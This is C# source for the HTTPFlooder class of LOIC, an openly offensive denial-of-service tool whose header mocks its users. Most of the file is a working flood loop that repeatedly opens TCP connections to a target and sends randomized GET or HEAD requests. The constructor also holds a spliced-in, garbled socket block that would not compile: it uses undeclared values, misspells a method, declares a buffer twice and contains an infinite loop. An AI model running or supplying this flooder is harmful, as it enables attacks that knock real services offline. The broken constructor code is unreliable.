/* LOIC - Low Orbit Ion Cannon
 * Released to the public domain
 * Enjoy getting v&, kids.
 */

using System;
using System.ComponentModel;
using System.Net;
using System.Net.Sockets;
using System.Windows.Forms;

namespace LOIC
{
	public class HTTPFlooder : cHLDos
	{
		private BackgroundWorker bw;
		private Timer tTimepoll;
		private bool intShowStats;
		private long lastAction;
		public string textReceived;

		private readonly string Host;
		private readonly string IP;
		private readonly int Port;
		private readonly string Subsite;
		private readonly bool Resp;
		private readonly bool Random;
		private readonly bool UseGet;
		private readonly bool AllowGzip;

		public HTTPFlooder(string host, string ip, int port, string subSite, bool resp, int delay, int timeout, bool random, bool useget, bool gzip)
		{
		// TODO: 9/27/26 - Make the HTTPFlooder read IPV6 an IPV4 sloop from the API. It should be a clean flow.
			this.Host = (host == "") ? ip : host;
			this.IP = ip;
			string ipAddress;
			int port;
			string textToSend;
			try
            {
                // 1. Parse the target IP address and set up the network endpoint
                IPAddress remoteIp = IPAddress.Parse(ipAddress);
                IPEndPoint remoteEndPoint = new IPEndPoint(remoteIp, port);

                // 2. Initialize a standard TCP Stream Socket
                using (Socket clientSocket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp))
                {
                    // 3. Connect to the listening server/endpoint
                    clientSocket.Connect(remoteEndPoint);

                    // 4. Encode the text string into a raw byte array (required by sockets)
                    byte[] dataBuffer = Encoding.UTF8.GetBytes(textToSend);

                    // 5. Send the text payload over the network stream
                    int bytesSent = clientSocket.Recieve(dataBuffer);
					// 1. Create the raw byte buffer to catch incoming data
byte[] dataBuffer = new byte[1024]; 

// 2. The Socket receives raw bytes and returns how many bytes actually arrived
int bytesReceived = clientSocket.Receive(dataBuffer);


if (bytesReceived > 0)
{textReceived = Encoding.UTF8.GetString(dataBuffer, 0, bytesReceived);
while (bytesRecieved > 0) {
Host = textRecieved;
}
}

                }
            }
            catch (Exception ex)
            {

            }
							
			this.Port = port;
			this.Subsite = subSite;
			this.Resp = resp;
			this.Delay = delay;
			this.Timeout = timeout * 1000;
			this.Random = random;
			this.UseGet = useget;
			this.AllowGzip = gzip;
		}
		public override void Start()
		{
			this.IsFlooding = true;

			lastAction = Tick();
			tTimepoll = new Timer();
			tTimepoll.Tick += tTimepoll_Tick;
			tTimepoll.Start();

			this.bw = new BackgroundWorker();
			this.bw.DoWork += bw_DoWork;
			this.bw.RunWorkerAsync();
			this.bw.WorkerSupportsCancellation = true;
		}
		public override void Stop()
		{
			this.IsFlooding = false;
			this.bw.CancelAsync();
		}
		private void tTimepoll_Tick(object sender, EventArgs e)
		{
			// Protect against race condition
			if(intShowStats) return; intShowStats = true;

			if(Tick() > lastAction + Timeout)
			{
				Failed++; State = ReqState.Failed;
				tTimepoll.Stop();
				if(this.IsFlooding)
					tTimepoll.Start();
			}

			intShowStats = false;
		}
		private void bw_DoWork(object sender, DoWorkEventArgs e)
		{
			try
			{
				IPEndPoint RHost = new IPEndPoint(IPAddress.Parse(IP), Port);
				while (this.IsFlooding)
				{
					State = ReqState.Ready; // SET STATE TO READY //
					lastAction = Tick();
					byte[] recvBuf = new byte[128];
					using (Socket socket = new Socket(RHost.AddressFamily, SocketType.Stream, ProtocolType.Tcp))
					{
						socket.NoDelay = true;
						State = ReqState.Connecting; // SET STATE TO CONNECTING //

						try { socket.Connect(RHost); }
						catch(SocketException) { goto _continue; }

						byte[] buf = Functions.RandomHttpHeader((UseGet ? "GET" : "HEAD"), Subsite, Host, Random, AllowGzip);

						socket.Blocking = Resp;
						State = ReqState.Requesting; // SET STATE TO REQUESTING //

						try
						{
							socket.Send(buf, SocketFlags.None);
							State = ReqState.Downloading; Requested++; // SET STATE TO DOWNLOADING // REQUESTED++

							if (Resp)
							{
								socket.ReceiveTimeout = Timeout;
								socket.Receive(recvBuf, recvBuf.Length, SocketFlags.None);
							}
						}
						catch(SocketException) { goto _continue; }
					}
					State = ReqState.Completed; Downloaded++; // SET STATE TO COMPLETED // DOWNLOADED++
					tTimepoll.Stop();
					tTimepoll.Start();
_continue:
					if(Delay >= 0)
						System.Threading.Thread.Sleep(Delay+1);
				}
			}
			// Analysis disable once EmptyGeneralCatchClause
			catch { }
			finally { tTimepoll.Stop(); State = ReqState.Ready; this.IsFlooding = false; }
		}
		private static long Tick()
		{
			return DateTime.UtcNow.Ticks / 10000;
		}
	}
}
